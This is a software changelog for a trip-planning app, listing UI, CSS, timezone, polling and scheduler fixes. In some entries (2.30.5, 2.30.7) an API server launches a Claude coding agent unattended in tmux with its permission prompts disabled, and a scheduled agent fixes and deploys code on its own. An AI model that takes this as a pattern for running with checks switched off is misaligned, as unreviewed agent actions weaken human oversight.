- Section title：`{query.trim().length >= 2 ? '搜尋結果' : '熱門景點'} · {region}`
- Favorites card：暫拔孤兒 star icon（沒 rating data 避免誤導），#114 backend follow-up 後補回
- 新 CSS class `.tp-add-stop-card-meta-sep`（separator 視覺）

### Added

- `tests/unit/add-stop-page-rating-and-title.test.ts` — 4 cases 對應 4 個 fix point

## [2.31.9] - 2026-05-16

**Perf: useTripSegments N+1 fix — TripPage 一次 fetch 取代每 day 一次。**

Trip 詳細頁有多少 day 就 mount 多少 `TimelineRail`，每個 `TimelineRail` 自己 call `useTripSegments(tripId)` → 5-day trip 平行打 5 個 `GET /api/trips/:id/segments`。同份 segments data 重複請求 5 次，浪費約 200-300ms。

### Added

- `src/contexts/TripSegmentsContext.tsx` — Provider 暴露 `{ segments, segmentMap, loading }` 給子樹共用
- `tests/unit/use-trip-segments-context.test.tsx` — 3 cases：context 存在不 fetch、多 hook caller 共用、context 缺席 hook 自己 fetch（EditEntryPage path）

### Changed

- `src/hooks/useTripSegments.ts`：hook 偵測 `TripSegmentsContext` 存在 → 直接讀 context；context 缺席 → 走原本 fetch path（保留 EditEntryPage / 其他獨立頁面 fallback）
- `src/pages/TripPage.tsx`：頂層 call 一次 `useTripSegments(activeTripId)`，用 `TripSegmentsContext.Provider` 包 main content；children TimelineRail 從 context 拿值

## [2.31.8] - 2026-05-16

**Fix: TravelPill 初始 render 閃顯反向 + AI 健檢 pending 文案 30s→3-7min。**

v2.31.7 prod QA 抓到兩個小 bug：

1. **TravelPill 閃顯反向（Bug #3）**：行程詳細頁初次載入瞬間，segments hook 還沒 resolve 時，TimelineRail 落地用 `entry.travel` fallback 渲染。v2.29.0 backend rewrite 後 `entry.travel` 從 `segmentsMap.get(from_entry_id=eid)` 取值，語意是「離開此 entry 到下一站」。但 UI pill 渲染位置在 (prev → curr) 中間，意思是「抵達 curr 的旅程」=「離開 prev」，應該讀 `prev.travel` 不是 `entry.travel`。Segments 載入後 segment prop 接手覆蓋 → 正確值，所以肉眼看起來只是「閃一下」但方向值是錯的（min/distance 對應錯 leg）。
2. **AI 健檢「30 秒內完成」文案誤導（Bug #4）**：實測 request #190 跑 3m46s、#196 跑 9 分鐘、#187 worst case 1h19m。30 秒是早期 mockup 期樂觀估計，後續 prompt 強化 + dimensions 拓展後實際時間拉長，文案沒更新 → user 等 1 分鐘就以為卡住。

### Changed

- `src/components/trip/TimelineRail.tsx`：fallback `travelObj` 從 `entry.travel` 改 `prev?.travel`（修正 v2.29.0 backend semantic 與 UI 渲染位置不符）
- `src/pages/TripHealthCheckPage.tsx`：empty state + pending state 「30 秒內完成」→ 「3-7 分鐘完成」
- `tests/unit/timeline-rail-segments-wiring.test.tsx`：更新 fallback test 對齊 v2.29.0 backend semantic（travel 改掛 prev = entry 1），新增 regression test 確認 travel on curr 不會誤觸發 fallback

## [2.31.7] - 2026-05-16

**Fix: D1 naive datetime UTC parsing — AI 健檢 / chat 時間戳顯示落差 TZ offset。**

v2.31.6 prod QA 抓到「AI 健檢 8 小時前完成」實際 7 分鐘前的 bug。Root cause: D1 `datetime('now')` 回傳 `YYYY-MM-DD HH:MM:SS` 無 Z 後綴，前端 `new Date(s)` 在 Chrome 被當 local time → 顯示落差 TZ offset 小時（TPE +8）。

Affected：
- `TripHealthCheckPage.formatTimestamp` → 「N 小時前完成」label
- `ChatPage.formatChatTime` + `formatDayDivider` + `buildMessagesWithDividers` → chat bubble HH:MM + day divider
- `SessionsPage.relativeTime` → session 列表「N 分鐘前」
- `DeveloperAppsPage` → app 建立日期

### Added

- `src/lib/parseUtcDate.ts` — 偵測 D1 naive datetime → 補 'Z' → UTC parse；ISO 8601 帶 Z/offset pass-through
- `tests/unit/parse-utc-date.test.ts` — 7 cases（D1 naive / millis / ISO Z / offset / null / garbage / 不重複加 Z）

### Changed

- 4 個 `new Date(iso)` 用 D1 字串的 callsite → `parseUtcDate(iso)`

**Chat polling robust 化 — 解 SSE 逾時後 silent 卡死 bug。**

User QA 回報：「等待更新技術逾時，剛剛送出的 request 沒回應」。Root cause 兩條無聲斷鏈：

1. **SSE server 上限 10 min** (`functions/api/requests/[id]/events.ts`) — 但 request #187 曾跑 1h19m、AI 健檢 5–7 min 是常態。timeout 後 server close stream
2. **EventSource auto-reconnect 不一定觸 client `onerror`** — 原本只有 `onerror → fallback to polling` 的 client 設計，server clean-close 觸發 browser 自動重連時走不到 fallback path → polling 永遠沒啟動 → 卡 spinner

### Changed

- `functions/api/requests/[id]/events.ts`：`MAX_DURATION_MS` `10 * 60 * 1000` → `30 * 60 * 1000`
- `src/hooks/useRequestSSE.ts`：重寫 — polling 永遠跑（safety-net 每 30s），SSE 退位成 latency optimization；第一個看到 terminal 的 source 贏，cleanup 雙方。401 → `errorReason='auth_expired'`，新增 `elapsedMs` 給 UI 顯示等待時間
- `src/pages/ChatPage.tsx`：用 new `errorReason` + `elapsedMs`；新增「AI 還在處理（已等候 N 分鐘）」提示（超過 3 min 顯示，避免 spinner-only 看起來卡死）；401 顯示「登入已過期，重新整理」CTA

### Added

- `tests/unit/use-request-sse.test.tsx`：6 cases — polling 跟 SSE 並行、polling 看到 completed、SSE message terminate polling、401 → auth_expired、elapsedMs 計時、null requestId no-op

## [2.31.5] - 2026-05-16

**`/tp-request` 兜底 cron 30 min → 10 min。**

CF Pages POST `/trigger` 仍是第一線即時觸發；30 min 兜底在 Tailscale Funnel 530 / Caddy 中斷等場景救援週期太長（一筆 trip_request 卡 open 最久要 30 min 才補救）。10 min 把 worst-case 拉短到 1/3。

每 10 min spawn 開銷：tmux session + bun + claude 啟動約 2-3s，empty-queue 路徑直接 self-destruct → 每次成本可忽略。

### Changed

- `scripts/tripline-api-server.ts`：`REQUEST_CRON_INTERVAL_MS` `30 * 60 * 1000` → `10 * 60 * 1000`

### Migration

- Deploy 順序：merge → `launchctl kickstart -k gui/501/com.tripline.api-server`
- 驗證點：log `Scheduled request-handler (/tp-request) every 10 min`

## [2.31.4] - 2026-05-16

**Remove dead `/tp-poi-enrich-monthly` schedule — batch 腳本 v2.23.0 已刪除。**

`scripts/poi-enrich-batch.ts`（OSM Nominatim 月度 enrich）在 commit `ac23d4e`（v2.23.0 Google Maps Platform 切換）已從 repo 移除。POI enrichment 流程已改：
- 新 POI 即時 enrich：`POST /api/pois/:id/enrich` 同步打 Google Place Details
- 既有 POI 30 天 refresh：`scripts/google-poi-refresh-30d.ts`（50 POI/day cap，由 daily-check 一併處理）

monthly batch skill 失去意義，每天 fire 都 day-1 guard early exit；真到 1 號會撞 `bun: No such file` 紅 Telegram 警報。

### Removed

- `scripts/tripline-api-server.ts`：`scheduleDaily(8, 0, '/tp-poi-enrich-monthly', 'poi-enrich')` schedule（v2.31.3 才加，沒等到觸發就拔）
- `.claude/skills/tp-poi-enrich-monthly/` + `.codex/skills/tp-poi-enrich-monthly/` 整個 skill 目錄

### Migration

- Deploy 順序：merge PR → `launchctl kickstart -k gui/501/com.tripline.api-server` 載入剩 2 schedules

## [2.31.3] - 2026-05-16

**api-server 內建多排程 cron 取代 launchd / Cowork — v2.30.18 band-aid 升級為主路徑。**

v2.30.5 把 schedulers 從 launchd 搬進 Claude Desktop Cowork，預期重啟保留任務；觀察到 Cowork `scheduled-tasks.json` 重啟會清空 + 2026-05 起 backend API 化讓「直接寫 JSON」失效 → 2026-05-07 起 cron 完全停跑（自動 reply 卡 11 天 / poi enrich + daily check 完全沒跑）。v2.30.18 加 15-min `/tp-request` 兜底 internal cron 但只覆蓋 1 個 schedule。

### Added

- `scripts/lib/schedule-daily.ts` — `computeNextDailyFire(now, hour, minute)` pure helper（setTimeout-to-next-occurrence ↔ setInterval 24h chain 的計算邏輯）
- `tests/unit/api-server-schedule-daily.test.ts` — 3 cases（目標時段晚/早於 now + 邊界等於 now 排到明天）
- `scripts/tripline-api-server.ts`：3 schedules
  - `/tp-request` 每 30 分鐘（兜底，CF Pages POST `/trigger` 仍是第一線即時觸發）
  - `/tp-daily-check` 每天 09:00（每日健康報告 + 自動 fix）
  - `/tp-poi-enrich-monthly` 每天 08:00（skill 內 day-1 guard 自行決定是否真的跑）
- `spawnTmuxRequest(skillCommand)` + `processLoop(source, skillCommand)` — 支援 ephemeral tmux session 傳遞不同 skill command（之前 hard-code `/tp-request`）
- `.claude/skills/tp-request/SKILL.md` + `.codex` mirror：step 2「無待處理請求」也跳到 self-destruct（之前 empty queue path 不砍 session → tmux 滯留到 30min orphan cleanup → cron 下一輪被 active session 擋掉）
- `.claude/skills/tp-daily-check/SKILL.md` + `.claude/skills/tp-poi-enrich-monthly/SKILL.md` + `.codex` mirror：新增 Self-destruct section（任何 termination path 都跑 `tmux kill-session`）

### Removed

- `scripts/tripline-api-server.ts` v2.30.18 的 `CRON_INTERVAL_MS = 15 * 60 * 1000` 單一 setInterval band-aid

### Migration

- 不需 D1 migration
- Deploy 順序：merge PR → CF Pages auto-deploy（不影響 api-server）→ `launchctl kickstart -k gui/501/com.tripline.api-server` 讓 mac mini restart 載入新 schedules
- 觀察點：log 出現 3 行 `Scheduled <label> ...` 表示註冊成功；隔日 09:00 / 08:00 看 daily-check / poi-enrich 是否觸發

## [2.30.13] - 2026-05-16

**TravelPill mobile margin cascade fix — v2.30.12 layout 緊湊化未生效在 mobile。**

QA prod (`/qa` + login) 發現 v2.30.12 改動實際在 mobile viewport (390x844) 上**沒生效**：

```
$B css '.tp-travel-pill-wrap' 'margin-left'
→ 92px (should be 44px)
```

### Root cause

`src/components/trip/TravelPill.tsx` SCOPED_STYLES 內**兩個** `@media (max-width: 760px)` block：

- v2.30.12 我加在 line 34-36：`.tp-travel-pill-wrap { margin: 6px 0 6px 44px; }`
- 舊 line 107-115 既有 block（未修）：`.tp-travel-pill-wrap { margin-left: 92px; }`

CSS cascade 後者勝出 → mobile 實際 margin-left = 92px，等同 v2.30.12 沒做。Desktop 因為沒落入 mobile media query 才正確顯示 56px。

### Fixed

- 將 v2.30.12 新增的 mobile @media block 合併進舊 mobile @media block（消除 cascade race）
- 舊 `.tp-travel-pill-wrap { margin-left: 92px; }` 改為 `margin: 6px 0 6px 44px;`（與設計值一致）

QA 確認 `.tp-rail-detail` mobile margin-left = 44px ✓（既有單一 @media block 無 cascade 問題）。只有 TravelPill 因為兩個 @media block 才中招。

### Verified

- `$B css '.tp-travel-pill-wrap' 'margin-left'` 在 mobile 應顯示 44px
- 1525 unit tests pass + typecheck clean

## [2.30.12] - 2026-05-16

**TimelineRail mobile 緊湊版型（移除 time col）+ 重新計算 toast feedback 精準化。**

User 兩個 issue：
- 「橫條紅框為什麼有車程未更新 按下重新計算無效」— recompute 沉默 fail（後端 0 段被算，前端只 show 通用 toast）
- 「長條紅框版面太空 移除這段空白 將右邊內容往左靠」+「行程展開後也是空白 調整讓版面緊湊」— rail 左側 time col 為空（user 沒填 entry.time），佔 50px 桌面 / 44px mobile 的 dead 寬度；expanded panel 與 TravelPill 因為對齊舊 dot 中心也 indent 過深。

### Changed — TimelineRail layout 緊湊

- `css/tokens.css` `.ocean-rail-item` grid 從 6-col `24 50 24 44 1fr 20` → 5-col `24 24 44 1fr 20`（移除 time col）；mobile 從 `20 44 24 36 1fr 16` → `20 24 36 1fr 16`
- `.ocean-rail-dot` 移 `grid-column: 3` → `2`
- `.ocean-rail-head` 移 `grid-column: 4 / span 3` → `3 / span 3`
- `src/components/trip/TimelineRail.tsx`:
  - 移除獨立 `<span className="ocean-rail-time">` JSX
  - 若 `entry.time` 有值，在 `.ocean-rail-sub` 行首加 `.ocean-rail-sub-time` chip（rail row 仍可看到時間，只是位置從左 col 改 inline sub line）
  - `.tp-rail-detail` margin-left desktop `110px → 56px`，mobile `92px → 44px`（對齊新 dot 中心 = item-pad + grip + gap + dot/2）
- `src/components/trip/TravelPill.tsx` `.tp-travel-pill-wrap` margin-left `110px → 56px`，新增 mobile `@media (max-width: 760px)` 設 `44px`
- `.ocean-rail-sub-time` 新 CSS：bold + tabular-nums + `var(--color-foreground)`，與 sub-type label 區隔

mobile 寬度節省 ~52px（44px time col + 8px gap），expanded panel 與 TravelPill 左 indent 從 92px → 44px 節省 48px。

### Changed — recompute toast 精準化

- `functions/api/trips/[id]/recompute-travel.ts`:
  - 新增 `pairsSkippedMissingCoords` counter（POI 缺 lat/lng 跳過時 ++）
  - response 加 field `pairsSkippedMissingCoords` 給 frontend 解析
- `src/components/trip/TimelineRail.tsx` `handleRecomputeTravel` 重寫 success branch：
  - 解析 response JSON 拿 `pairsComputed` / `pairsSkippedMissingCoords` / `errorsDetail`
  - `computed === 0 && missing > 0` → `「X 段缺少 POI 座標無法計算，請補上 lat/lng」`
  - `computed === 0 && errs > 0` → `「X 段重算失敗（Google Routes API）」`
  - `computed === 0` → `「沒有可重算的車程」`
  - `errs > 0 || missing > 0` → `「重算 X 段，Y 段跳過」`
  - 一般 success → `「已重新計算 X 段車程」`

避免「車程未更新 重新計算」按下後系統明明 0 段被算卻 show「車程已重新計算」誤導 user。

### Tests

- 1525 unit tests pass (181 files)
- typecheck clean
- `tests/unit/timeline-rail-stale-travel.test.tsx` 3 個 mock response 補上 `json()` method（avoid 我的新 parsing 在 mock 上 TypeError）

## [2.30.11] - 2026-05-15

**DaySection ocean-hero `STOPS/Start/End` stats block 移除 — 與 `heroSub`「7 個 stops · 33 km · 預估 X 小時」資訊重複。**

DayHero 卡片視覺：標題下方 `heroSub` 已顯示「N 個 stops · X km · 預估 Y 小時」字串，下方又有分隔線 + 3-col stats grid 重複顯示「STOPS / 7 / Start / End」（screenshot 紅框）。User 指出重複，刪 stats grid 保留 heroSub。

### Removed

- `src/components/trip/DaySection.tsx`：`<div className="ocean-hero-stats">` 整個 JSX block（21 行）— 含 Stops / Start / End 3 個 `<div className="ocean-hero-stat">`。`bounds` / `totalHours` 變數仍保留（feed 進 `heroSub` 文字組成）
- `css/tokens.css` 4 個 dead CSS class block：
  - `.ocean-hero-stats`（3-col grid + 上方淡白色分隔線，~9 lines）
  - `.ocean-hero-stat`（label 上 value 下 block，~5 lines）
  - `.ocean-hero-stat-label`（uppercase eyebrow label，~7 lines）
  - `.ocean-hero-stat-value`（18px / 16px mobile，~5 lines）
- `.ocean-hero-summary` orphan class（無 React consumer）順手清掉
- `@media (min-width: 961px)` 內 `.ocean-hero-stat-value` desktop font-size override
- `@media (max-width: 760px)` 內 `.ocean-hero-stat-value` mobile font-size override
- `body.print-mode .ocean-hero-stat` / `body.print-mode .ocean-hero-stat-label, body.print-mode .ocean-hero-stat-value` 2 條 print-mode override

### Tests

- 1525 unit tests pass (181 files)
- typecheck clean

## [2.30.10] - 2026-05-15

**`/account/appearance` 移除「主題色 / 選擇色票」card grid — 跟「深淺模式」ThemeToggle 重複。**

`AppearanceSettingsPage` 原本兩個 section 都操控同一個 `colorMode` state（淺/自動/深）：
- 上方「深淺模式」：`<ThemeToggle>` pill 選 toggle
- 下方「主題色 / 選擇色票」：`COLOR_MODE_OPTIONS` card grid 預覽 + 點選

User 指出功能重複，刪掉下半段保留 ThemeToggle。連帶清掉 dead code：

### Removed

- `src/pages/AppearanceSettingsPage.tsx`：刪「主題色」section JSX、`useDarkMode` hook 呼叫（page-level 不再需要 colorMode state，`<ThemeToggle>` 自己管）、`COLOR_MODE_OPTIONS` / `clsx` import、`.tp-appearance-modes-grid` CSS class
- `src/lib/appearance.ts` 整檔刪除（唯一 export `COLOR_MODE_OPTIONS` 已無消費者）
- `css/tokens.css`：刪 `.color-mode-card` / `.color-mode-preview` / `.color-mode-{light,dark,auto}` 整 family（~33 lines）+ `--cmp-light-{bg,surface,input}` / `--cmp-dark-{bg,surface,input}` 6 個變數（color-mode preview mini UI 專用，無其他 consumer）
- `tests/unit/tokens-css.test.ts:84`：`.color-mode-card` 存在斷言改為 not.toContain

### Tests

- 1525 unit tests pass (181 files)
- typecheck clean

## [2.30.9] - 2026-05-15

**`scripts/_archived/` 整個目錄刪除 — User 規則「不使用的就刪除」。**

v2.30.8 把 3 支 stale script 搬進 `scripts/_archived/`，但 user 表態「不使用的就刪除」 — archive 不是答案，刪掉才是。本 PR 把 `scripts/_archived/` 整個目錄 8 支 one-shot script 一次清掉：

### Removed

- `scripts/_archived/backfill-pois.js`
- `scripts/_archived/backfill-user-id.js` (v2.30.8 剛搬進來)
- `scripts/_archived/migrate-docs-to-v2.js`
- `scripts/_archived/migrate-md-to-d1.js`
- `scripts/_archived/migrate-pois.js`
- `scripts/_archived/migrate-trip-docs.js`
- `scripts/_archived/resolve-poi-collisions.js` (v2.30.8 剛搬進來)
- `scripts/_archived/verify-user-backfill.ts` (v2.30.8 剛搬進來)

### Why safe

全 8 支都是 one-shot migration / backfill script，prod 已跑過、obsolete。Active code 0 reference（grep 確認）；CHANGELOG 與 `openspec/changes/archive/` historical doc 提到不算 reference — 純歷史記載，無 functional dependency。日後若需要重現 migration pattern，可從 git history 撈（`git log --all --diff-filter=D --name-only -- scripts/_archived/` 找 commit 還原）。

## [2.30.8] - 2026-05-15

**Dropped-table 殘留清理 — dump-d1 table list 對齊 v2.30 schema + 3 支 stale one-shot script 歸檔。**

User 觸發完整 audit「檢查還有沒有使用到 drop table 的程式碼」。掃 active code SQL 操作（FROM/JOIN/INTO/UPDATE/DELETE）發現 1 個 active bug + 3 支 stale script。其他 hit 全部是 historical comment / migration test 字串斷言 / endpoint URL 路徑保留 backward compat，無 active SQL ops。

### Fixed

- **`scripts/dump-d1.js:7` table list 對齊現況**：移除 dropped `trip_pois`（v2.29.0 migration 0061+0062）；補上 v2.22+v2.27+v2.x 加入的新表：
  - `trip_entry_pois`（v2.27.0 multi-POI per entry junction）
  - `trip_segments`（v2.x travel segment）
  - `trip_destinations`（trip 目的地清單）
  - `trip_invitations`（V2 OAuth signup invite）
  - `poi_favorites`（v2.22.0 rename from `saved_pois`）
  - `users`（V2 OAuth）
  - `companion_request_actions`（v2.22.0 companion quota gate）
  不含 ephemeral infra（`api_logs` / `pois_search_cache` / `rate_limit_buckets` / `oauth_models` / `session_devices` / `auth_audit_log` / `auth_identities` / `client_apps` / `error_reports` / `app_settings`）— 純 cache / log / config，無 user-data 價值。
  舊版每次跑 backup 對 `trip_pois` 觸發 D1 400 + 漏 backup 新表 ~7 種 user-data。

### Archived

3 支 stale one-shot script 搬進 `scripts/_archived/`（同既有 `migrate-pois.js` pattern）：

- **`scripts/resolve-poi-collisions.js`** → `scripts/_archived/`：pre-migration-0027 一次性 collision resolver，引用 `trip_pois`（DROPPED）+ `trip_entries.poi_id`（DROPPED v2.29.0 phase 2）。
- **`scripts/backfill-user-id.js`** → `scripts/_archived/`：V2-P1 prep backfill (migration 0033 era)，`UPDATE saved_pois` / `UPDATE trip_ideas`（兩表都 DROPPED）。
- **`scripts/verify-user-backfill.ts`** → `scripts/_archived/`：V2-P1 cutover hard gate，驗證 `saved_pois.email` / `trip_ideas.added_by` 都能 resolve 到 `users.id`。Migration 0046+0047 跑完後 obsolete。

跑這 3 支會 crash on D1 400（query dropped table），歸檔避免誤觸。

### Verified safe (historical comments only)

掃描中其他 hit 都是無 SQL ops 的 historical 文字參照：

- `functions/api/trips/[id]/entries/[eid]/trip-pois.ts` — endpoint URL 路徑保留 backward compat，內部寫 `trip_entry_pois`
- `functions/api/{_poi,trips/[id]/days/_merge,trips/[id]/days/[num],trips/[id].ts,trips/[id]/audit/[aid]/rollback,trips/[id]/days,trips/[id]/entries/[eid],pois/[id]}.ts` — v2.29.0 trip_pois rip-out 說明 comment
- `scripts/daily-report.js:283` — comment only（actual SELECT 在 v2.30.4 已修）
- `tests/api/{oauth-signup,permissions-post,account-stats,invitations-list-revoke,trips}.integration.test.ts` — TODO v2.20.1 comment + 舊 schema SQL 字串斷言（測 migration 內容，不對 prod D1 跑）
- `tests/unit/migration-0033-add-user-id-columns.test.ts` — 測 migration 0033 SQL 字串斷言
- `tests/e2e/api-mocks.js:68` — 純 comment
- `src/types/api.ts` / `src/lib/trip-url.ts` / `src/components/trip/InfoBox.tsx` — comment

## [2.30.7] - 2026-05-15

**Revert v2.30.6 over-removal + 改用 ephemeral tmux session 跑 claude（無 `-p` flag）。**

v2.30.6 (PR #546) 誤解 user 指令「替換 claude -p」做過度刪除 — 整支 `processLoop` / `runClaude` / `POST /trigger` endpoint 全砍。User 澄清「不是整個移除 只是移除-p參數」。本 PR 先 `git revert 7d6b324` 還原 v2.30.6 刪除的 trigger/processLoop 結構，再把 `claude -p` spawn pattern 換成 ephemeral tmux session pattern：固定 prefix `tripline-request-` + timestamp suffix 命名、skill 處理完自殺、orphan > 30min 由 API server 強取回收。

### Reverted

- `Revert "v2.30.6 chore: remove last claude -p spawn (api-server /trigger 廢除) (#546)"` — 還原刪掉的 `runClaude` / `processLoop` / `fetchOldestOpen` / `patchStatus` / `authedFetch` / `authHeaders` / `POST /trigger` endpoint / state vars / `child_process` import / `recordEmailEvent` + `alertAdminTelegram` 用法 / `tests/unit/api-server-process-loop.test.js`

### Changed

- `scripts/tripline-api-server.ts`：
  - `runClaude()` → `spawnTmuxRequest()`：以 `spawnSync('tmux', ['new-session', '-d', '-s', name, ...])` 開 detached session，session 內跑 `claude --dangerously-skip-permissions --name <session>`（**移除 `-p` flag**，但仍 `--dangerously-skip-permissions` 因為非 TTY 自動 skip workspace trust）。Inject `TRIPLINE_API_TOKEN` + `TRIPLINE_TMUX_SESSION` env var 給 skill 用
  - 新 `cleanupOrphans(maxAgeMs)`：parse `tmux ls -F` 找 `tripline-request-*` session > 30 min 強取 kill
  - 新 `hasActiveSession()`：檢查是否有 active session（同時只允一個 — 避免 race condition）
  - `processLoop()` 大幅簡化：`cleanupOrphans → hasActiveSession check → spawnTmuxRequest`（單次 fire-and-forget，**不再 loop**）。skill 自己 drain queue 不需要 API server iterate
  - 刪 `fetchOldestOpen` / `patchStatus` / `authedFetch` / `authHeaders` / `TripRequest` interface / `CLAUDE_TIMEOUT_MS` / `API_BASE`：skill 自己處理 queue + PATCH status
  - 改 `spawn` → `spawnSync`（tmux 操作 synchronous，無 streaming buffer 需求）
- `.claude/skills/tp-request/SKILL.md` + `.codex/skills/tp-request/SKILL.md`：結尾加 self-destruct 段落
  ```bash
  if [ -n "$TRIPLINE_TMUX_SESSION" ]; then
    tmux kill-session -t "$TRIPLINE_TMUX_SESSION" 2>/dev/null || true
  fi
  ```
  Cowork 觸發時無 `TRIPLINE_TMUX_SESSION` env var → skip（Cowork 自管 session lifecycle）
- `tests/unit/api-server-process-loop.test.js`：移除 `consecutiveFailures` simulated test（行為已不存在），保留 health endpoint 結構 + verifyAuth + session prefix 命名測試（3 條）

### Why tmux ephemeral

- ✓ 隱藏執行（detached session，無視窗）
- ✓ 沒 `-p` flag（user 明確要求）
- ✓ 同時只允一個（避免 race condition 兩個 claude 競爭同 D1 request）
- ✓ Ephemeral（用完即砍，避免 context 累積成本爆炸）
- ✓ Orphan 30min 自動回收（token TTL 1h 之內 cleanup 一定發生）
- ⚠ Concurrent /trigger 期間第二個 call 直接 return（active session 仍在 drain queue）

### Tests

- 1525 unit tests pass (181 files)
- typecheck clean
- npm test:api `tests/api/requests.integration.test.ts` 9 passed (未動 trigger caller，仍 fire-and-forget)

## [2.30.5] - 2026-05-15

**Schedulers → Claude Cowork migration — 3 支 launchd-driven scheduler 全部廢除。**

2026-05-11 LaunchAgent → LaunchDaemon migration 引入 keychain isolation regression：LaunchDaemon `UserName=ray` 雖標 user 但跑 pre-login system context，沒附著 user keychain session → `claude -p` CLI OAuth token unreachable → daily-check Phase 2 自動修復 / tp-request 處理全部沉默失敗（user 描述「改排程執行方式抓不到授權了」）。本 PR 不修 keychain 問題本身，改用 Claude Desktop 內建的 **Cowork scheduled task** 直接觸發 skill — Cowork 跑在使用者 session 內，自然繼承 keychain + shell env，零 auth 設定，順便消滅所有 `claude -p` headless invocation。

### Removed

- `scripts/daily-check-scheduler.sh` / `scripts/tp-request-scheduler.sh` / `scripts/poi-enrich-scheduler.sh` — 3 支 .sh wrapper 整支刪掉
- `scripts/com.tripline.daily-check.plist` / `scripts/com.tripline.request-job.plist` — launchd 設定檔 source 刪除（user 手動 bootout `/Library/LaunchDaemons/` 或 `~/Library/LaunchAgents/` 既有 install 透過 `scripts/migrate-launchd-to-cowork.sh`）
- `scripts/install-daily-check-launchdaemon.sh` — daemon install helper 過時
- `scripts/register-daily-check.ps1` / `scripts/register-scheduler.ps1` / `scripts/tp-request-scheduler.ps1` / `scripts/unregister-scheduler.ps1` — Windows PowerShell 排程 wrapper（專案 2026-04 已遷 macOS，PS1 為歷史殘留）
- `scripts/lib/scheduler-common.sh` — 無 .sh 呼叫者後失去意義（env loading 改 skill 內直呼 `scripts/lib/load-env.mjs`）

### Added

- `.claude/skills/tp-poi-enrich-monthly/SKILL.md` — 新 skill 取代 `poi-enrich-scheduler.sh`，Cowork Daily fire + skill 內 `if [ "$(date +%d)" != "01" ]; then exit 0; fi`（Cowork 不支援 monthly 頻率，30 次 noop fire 換 monthly 一次 batch）
- `scripts/lib/send-telegram.sh` — 3 支 scheduler 重複 Telegram bot wrapper 抽出共用 helper（`bash scripts/lib/send-telegram.sh "<msg>"`）
- `scripts/lib/build-daily-check-msg.js` — daily-check report JSON → Telegram 訊息 builder（抽自 `daily-check-scheduler.sh` 的 inline `build_telegram_msg()` Node script）
- `scripts/migrate-launchd-to-cowork.sh` — 使用者手動跑一次：bootout 舊 LaunchDaemon `/Library/LaunchDaemons/com.tripline.daily-check.plist` + LaunchAgent `~/Library/LaunchAgents/com.tripline.{request-job,poi-enrich-monthly}.plist`，rm `~/.local/bin/tripline-daily-check.sh` + `~/.local/bin/tripline-poi-enrich-monthly.sh`

### Changed

- `.claude/skills/tp-daily-check/SKILL.md` 重寫：Phase 1 改 Bash tool 直呼 `node scripts/daily-check.js` + Phase 2 in-session auto-fix（同 Cowork session 內走 `/tp-code-verify` → `/ship` → `/land-and-deploy`，不再 spawn 新 `claude -p` process）+ Phase 3 `bash scripts/lib/send-telegram.sh`
- `.claude/skills/tp-request/SKILL.md` 觸發模式段落改 Cowork Hourly（接受 hourly latency，從原 15 min 降級換取 keychain isolation 修復）；env loading 走 `scripts/lib/load-env.mjs`，token 走 `scripts/lib/get-tripline-token.js`
- `scripts/daily-check.js:querySchedulerErrors()` 移除 `tp-request` / `daily-check` error-log scan（Cowork session 失敗 surface 在 Telegram + fix-result.json，不再寫 `.error.log`）；保留 `api-server` stderr scan（LaunchAgent 仍長駐）
- `ARCHITECTURE.md` poi-enrich 排程段落改指向 `.claude/skills/tp-poi-enrich-monthly/`
- `.codex/skills/tp-{daily-check,request,poi-enrich-monthly}/SKILL.md` mirror 同步

### Manual steps after merge

1. `bash scripts/migrate-launchd-to-cowork.sh` — bootout 舊 launchd
2. Claude Desktop → Cowork → 建 3 個 scheduled task（task name 列在每個 SKILL.md 開頭「排程」段）：
   - `Tripline Daily Check` / Daily / `/tp-daily-check` / working folder `/Users/ray/Projects/trip-planner`
   - `Tripline Request Handler` / Hourly / `/tp-request` / 同 folder
   - `Tripline POI Enrich Monthly` / Daily / `/tp-poi-enrich-monthly` / 同 folder

## [2.30.4] - 2026-05-15

**Daily-check follow-up fixes — daily-report `trip_pois` stale SELECT + skill docs `POST /api/poi-search` → `GET`。**

兩個 2026-05-15 daily-check 告警的 root cause 修法：

### Fixed

- **`scripts/daily-report.js:285` stale `trip_pois` table SELECT**：v2.29.0 (PR #527, migration 0061+0062) trip_pois rip-out 後該 table 已 DROP，但 daily-report 的孤立 POI 偵測仍 query `trip_pois`，每天觸發 D1 400 → Telegram「⚠️ Tripline 資料異常 偵測失敗：D1 query failed: 400」告警。改 query 新 canonical table `trip_entry_pois`（保留同樣孤立 PO I 偵測語意）。同 PR #535 (queryRequestErrors fix v2.29.3) pattern。
- **4 個 skill docs `POST /api/poi-search` → `GET`**：`functions/api/poi-search.ts` 只 export `onRequestGet`，但 `.claude/skills/tp-search-strategies/SKILL.md` × 2 處 + `.claude/skills/tp-request/SKILL.md:154` + `.claude/skills/tp-shared/references/poi-spec.md` × 3 處 + `.codex/` mirror (3 處) 寫成 POST。LLM 跟著 doc 用 POST → 405 ×4/day api_logs 噪音。改 GET + curl `-G --data-urlencode "q=..."`。Frontend callers (`usePoiSearch.ts` / `ExplorePage.tsx` / `google-poi-initial-backfill.ts`) 本來就 GET 正確，這次只動 docs。

### Notes

- 5/14 daily-check fix-result 早診斷出 POST/GET 問題，本來說「等 v2.30 segment-mode-rework land 後另開分支」— 今天順手清掉
- 第三個 daily-check 告警「Phase 2 fix-result 缺失」root cause 是 LaunchDaemon ↔ macOS Keychain isolation（claude CLI OAuth 存 user keychain，LaunchDaemon 雖 `UserName=ray` 但跑 pre-login system context 沒附著 user keychain session）。本 PR 不處理 — 屬於 scheduler infra issue，需另外決策（split LaunchAgent for claude + LaunchDaemon for daily-check.js，或用 ANTHROPIC_API_KEY env 繞 keychain）

## [2.30.3] - 2026-05-15

**`.tp-action-btn` family 抽出共用 — poi-favorites-rename §13 收尾。**

PoiFavoritesPage 既有 `.favorites-toolbar-btn` 系列（base / ghost / destructive）跟 ExplorePage 重複定義同 pattern（後者實際 JSX 從未 reference，是 dead CSS）。抽出 universal `.tp-action-btn` family 至 `css/tokens.css`，配合 design tokens canonical destructive 色（`--color-destructive` / `--color-destructive-bg`）。`§13` Shared component extract（`<PageErrorState>` / `<EmptyState>` 已在 v2.29.x 完成）這次補上最後 button family。

### Changed

- `css/tokens.css`：新增 `.tp-action-btn` + `.tp-action-btn--ghost` + `.tp-action-btn--destructive`（BEM 風格 modifier，對齊 `.tp-page-bottom-bar--end` 既有 pattern）
- `src/pages/PoiFavoritesPage.tsx`：
  - SCOPED_STYLES 移除 `.favorites-toolbar-btn` 3 條 rules
